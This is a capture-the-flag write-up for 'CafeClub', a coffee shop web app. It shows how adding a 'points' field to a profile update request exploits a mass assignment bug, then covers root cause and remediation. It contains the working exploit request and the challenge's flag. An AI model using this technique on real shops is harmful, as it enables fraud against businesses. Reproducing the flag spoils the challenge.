# CafeClub — CTF Write-up

## Challenge Summary

CafeClub is a coffee shop application with normal ecommerce features: accounts, products, a cart, gift cards, and a user profile.

The important bug was in the profile update flow. The frontend only exposed normal editable fields such as name, email, address, and phone number, but the backend accepted extra properties in the JSON body.

That meant the profile endpoint was vulnerable to mass assignment. By adding a `points` field to the profile update request, I could change my account balance directly. Once I had enough points, the gift card flow became usable and revealed the flag.

## Initial Recon

After opening the challenge site, I found a polished coffee store with product listings and account-based features.

![home page](images/homepage.png)

Creating a normal user account gave access to the main shop pages. Burp showed the registration request returning a bearer token and a user object:

```http
POST /api/register
Content-Type: application/json

{
  "username": "tester",
  "email": "tester@example.com",
  "password": "tester",
  "full_name": "tester",
  "address": "tester",
  "phone": "tester"
}
```

The response included the account profile:

```json
{
  "token": "<redacted>",
  "user": {
    "id": 5,
    "username": "tester",
    "email": "tester@example.com",
    "full_name": "tester",
    "address": "tester",
    "phone": "tester",
    "points": 0,
    "role": "user"
  }
}
```

The `points` field stood out because it was returned by the API but was not something the user should be able to edit directly.

## Mapping The API

Browsing the application produced the following useful endpoints:

```http
POST /api/register
GET /api/products
GET /api/cart
GET /api/giftcards
GET /api/profile
PUT /api/profile
```

The profile page used this request when saving account details:

```http
PUT /api/profile
Authorization: Bearer <redacted>
Content-Type: application/json

{
  "full_name": "tester",
  "email": "tester@example.com",
  "address": "tester",
  "phone": "tester"
}
```

The server accepted the update and returned a simple success message:

```json
{
  "message": "Profile updated successfully"
}
```

At this point, the key question was whether the backend only updated those four fields, or whether it blindly copied extra JSON properties onto the user record.

## Testing For Mass Assignment

Because the registration and profile responses included fields like `points` and `role`, I tested whether those fields could be supplied back to the profile update endpoint.

I first kept the normal profile fields unchanged and added a `points` property:

```http
PUT /api/profile
Authorization: Bearer <redacted>
Content-Type: application/json

{
  "full_name": "tester",
  "email": "tester@example.com",
  "address": "tester",
  "phone": "tester",
  "points": 999999
}
```

The request still returned success.

After refreshing the profile, the account showed the updated points balance. That confirmed the endpoint was not using a strict allowlist of editable fields.

The vulnerable flow was effectively:

```text
user-controlled JSON -> profile update handler -> user.points
```

The frontend did not expose a points editor, but the backend trusted the entire request body.

## Abusing The Points Balance

With a high points balance, I moved to the gift cards page.

Before the mass assignment, the account had no gift cards and no usable balance:

```json
{
  "giftCards": [],
  "totalBalance": 0
}
```

After changing the points value through `PUT /api/profile`, the application treated the account as if it legitimately had enough points. The gift card feature could then be used to claim or purchase the protected reward.

I am redacting the instance-specific request values here, but the important part was that the server trusted the modified `points` value from the profile update.

## Getting The Flag

Once the points balance was raised, the gift card/reward flow exposed the flag.

![flag](images/flag.png)

The flag was:

```text
bug{aZTTn6YqcCHguQrAiNrug3g87kZBfi59}
```

## Root Cause

The root cause was mass assignment in the profile update endpoint.

The application distinguished between editable and non-editable fields in the frontend, but the backend did not enforce the same boundary. Sensitive account properties such as `points` were included in API responses and were also accepted during updates.

A safer backend design would have treated the request body as untrusted and copied only explicitly allowed fields:

```text
allowed update fields: full_name, email, address, phone
rejected fields: id, role, points, balance, created_at, internal fields
```

Instead, the server appeared to update user records using request data too broadly.

## Impact

An attacker could modify account properties that should be server-controlled.

In this challenge, changing `points` was enough to unlock the reward flow and recover the flag. In a real ecommerce app, the same bug could allow users to alter loyalty points, account balance, roles, discount state, order status, or other privileged fields.

## Remediation

The profile update endpoint should use a strict allowlist of editable fields.

For example:

* Accept only `full_name`, `email`, `address`, and `phone`
* Ignore or reject unexpected JSON properties
* Keep `points`, `role`, `id`, and balance-related fields server-controlled
* Validate types and ranges for every accepted field
* Avoid passing raw request bodies directly into database update calls
* Add tests that try to update protected fields through normal user endpoints

A safer update pattern would be:

```text
request body -> validate allowed fields -> update only allowed columns
```

Fields used for authorization, payments, rewards, or account state should never be writable through a generic profile update route.

## Conclusion

CafeClub was vulnerable because the backend trusted extra fields in the profile update JSON.

I registered a normal account, noticed that the API returned a server-controlled `points` field, and then added that field to the `PUT /api/profile` request. The server accepted the modified value, which let me use the reward flow and reveal the flag:

```text
bug{aZTTn6YqcCHguQrAiNrug3g87kZBfi59}
```

This was a classic mass assignment issue leading to unauthorized modification of account state.
